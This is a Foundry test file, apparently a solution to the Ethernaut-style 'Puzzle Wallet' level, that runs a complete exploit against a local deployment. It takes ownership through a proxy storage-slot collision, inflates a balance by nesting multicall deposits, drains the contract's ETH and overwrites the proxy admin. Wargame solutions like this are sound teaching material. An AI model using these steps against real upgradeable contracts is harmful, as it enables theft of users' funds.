// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../../src/levels/Level24_PuzzleWallet.sol";
import "../../src/levels/UpgradeableProxy-08.sol";

contract Level24Test is Test {
    PuzzleProxy public proxy;
    PuzzleWallet public wallet;
    address attacker = makeAddr("attacker");

    function setUp() public {
        // deploy implementation
        PuzzleWallet walletImpl = new PuzzleWallet();

        // init data calls init() on deployment
        bytes memory initData = abi.encodeWithSignature(
            "init(uint256)",
            100 ether
        );

        // deploy proxy
        proxy = new PuzzleProxy(
            address(this),
            address(walletImpl),
            initData
        );

        // interact through proxy
        wallet = PuzzleWallet(address(proxy));

        // give proxy 0.001 ETH (simulating existing balance)
        vm.deal(address(proxy), 0.001 ether);
        vm.deal(attacker, 0.001 ether);
    }

    function test_Exploit() public {
        // ─────────────────────────────────────
        // Step 1 — become owner via slot collision
        // proposeNewAdmin writes to slot 0 = pendingAdmin
        // slot 0 in wallet = owner
        // so we become owner of PuzzleWallet
        // ─────────────────────────────────────
        proxy.proposeNewAdmin(attacker);
        assertEq(wallet.owner(), attacker, "Not owner");

        // ─────────────────────────────────────
        // Step 2 — whitelist attacker
        // only owner can whitelist
        // ─────────────────────────────────────
        vm.startPrank(attacker);
        wallet.addToWhitelist(attacker);
        assertEq(wallet.whitelisted(attacker), true, "Not whitelisted");

        // ─────────────────────────────────────
        // Step 3 — multicall trick
        // send 0.001 ETH but get credit for 0.002 ETH
        // by nesting multicall inside multicall
        // ─────────────────────────────────────

        // build deposit calldata
        bytes memory depositData = abi.encodeWithSelector(
            wallet.deposit.selector
        );

        // build inner multicall with deposit
        bytes memory innerMulticall = abi.encodeWithSelector(
            wallet.multicall.selector,
            toArray(depositData)
        );

        // build outer multicall with deposit + inner multicall
        bytes[] memory outerData = new bytes[](2);
        outerData[0] = depositData;    // first deposit
        outerData[1] = innerMulticall; // second deposit via nested multicall

        // send 0.001 ETH → gets credited as 0.002 ETH
        wallet.multicall{value: 0.001 ether}(outerData);

        // verify balance inflation
        assertEq(wallet.balances(attacker), 0.002 ether, "Balance not inflated");
        assertEq(address(proxy).balance, 0.002 ether, "Wrong proxy balance");

        // ─────────────────────────────────────
        // Step 4 — drain the proxy
        // balances[attacker] = 0.002 ETH
        // actual balance = 0.002 ETH
        // execute drains everything
        // ─────────────────────────────────────
        wallet.execute(attacker, 0.002 ether, "");
        assertEq(address(proxy).balance, 0, "Not drained");

        // ─────────────────────────────────────
        // Step 5 — become admin via slot collision
        // setMaxBalance writes to slot 1 = maxBalance in wallet
        // slot 1 in proxy = admin
        // passing our address as uint256 overwrites admin
        // ─────────────────────────────────────
        wallet.setMaxBalance(uint256(uint160(attacker)));

        vm.stopPrank();

        // ─────────────────────────────────────
        // Assert — we are now admin of proxy
        // ─────────────────────────────────────
        assertEq(proxy.admin(), attacker, "Not admin!");
    }

    // helper to convert single bytes to bytes array
    function toArray(bytes memory data) 
        internal 
        pure 
        returns (bytes[] memory) 
    {
        bytes[] memory arr = new bytes[](1);
        arr[0] = data;
        return arr;
    }
}